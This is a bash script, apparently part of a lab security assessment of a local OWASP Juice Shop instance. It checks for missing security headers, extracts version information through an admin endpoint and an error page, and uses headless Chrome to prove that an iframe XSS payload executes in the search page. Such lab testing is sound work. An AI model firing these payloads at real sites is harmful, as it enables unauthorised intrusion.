#!/bin/bash
# 10 — XSS dans la recherche, prouvé par un navigateur ; en-têtes manquants.
set -uo pipefail
B=http://127.0.0.1:3000
CD=http://127.0.0.1:9515
TMP=$(mktemp -d)
CHROME_PID=""
cleanup() {
    [ -n "${SID:-}" ] && curl -s -X DELETE "$CD/session/$SID" >/dev/null 2>&1
    [ -n "$CHROME_PID" ] && kill "$CHROME_PID" 2>/dev/null
    rm -rf "$TMP"
}
trap cleanup EXIT

echo "=== En-têtes de sécurité ==="
for h in content-security-policy strict-transport-security \
         referrer-policy permissions-policy; do
    if curl -sI "$B/" | tr -d '\r' | grep -qi "^$h:"; then
        printf '  %-28s présent\n' "$h"
    else
        printf '  %-28s absent\n' "$h"
    fi
done

echo
echo "=== Versions divulguées ==="
printf '  endpoint applicatif : %s\n' \
    "$(curl -s "$B/rest/admin/application-version")"
printf '  page d’erreur       : %s\n' \
    "$(curl -s "$B/rest/products/search?q=a%27" | grep -oE 'OWASP Juice Shop \(Express [^)]+\)' | head -1)"

echo
echo "=== Preuve d’exécution du XSS ==="
chromedriver --port=9515 >"$TMP/chromedriver.log" 2>&1 &
CHROME_PID=$!
for i in $(seq 1 20); do
    curl -s -o /dev/null "$CD/status" && break
    sleep 0.5
done
SID=$(curl -s -X POST "$CD/session" -H 'Content-Type: application/json' \
    -d '{"capabilities":{"alwaysMatch":{"browserName":"chrome","goog:chromeOptions":{"args":["--headless=new","--no-sandbox","--disable-gpu","--window-size=1280,800"]}}}}' \
    | jq -r '.value.sessionId')
printf '  session chromedriver : %s\n' "$SID"

PAYLOAD=$(python3 - <<'PY'
import urllib.parse
q = '<iframe src="javascript:parent.document.title=\'XSS-PROUVE\'">'
print(urllib.parse.quote(q, safe=''))
PY
)
curl -s -X POST "$CD/session/$SID/url" -H 'Content-Type: application/json' \
    -d "{\"url\":\"$B/#/search?q=$PAYLOAD\"}" >/dev/null
sleep 4
titre=$(curl -s "$CD/session/$SID/title" | jq -r '.value')
printf '  charge utile : %s\n' '<iframe src="javascript:parent.document.title=…">'
printf '  titre du document après chargement : %s\n' "$titre"
[ "$titre" = "XSS-PROUVE" ] && echo '  → le script injecté s’est exécuté dans le navigateur' \
                             || echo '  → non exécuté'

nb=$(curl -s -X POST "$CD/session/$SID/execute/sync" -H 'Content-Type: application/json' \
    -d '{"script":"return document.querySelectorAll(\"iframe\").length","args":[]}' | jq -r '.value')
printf '  iframes injectées dans le DOM : %s\n' "$nb"
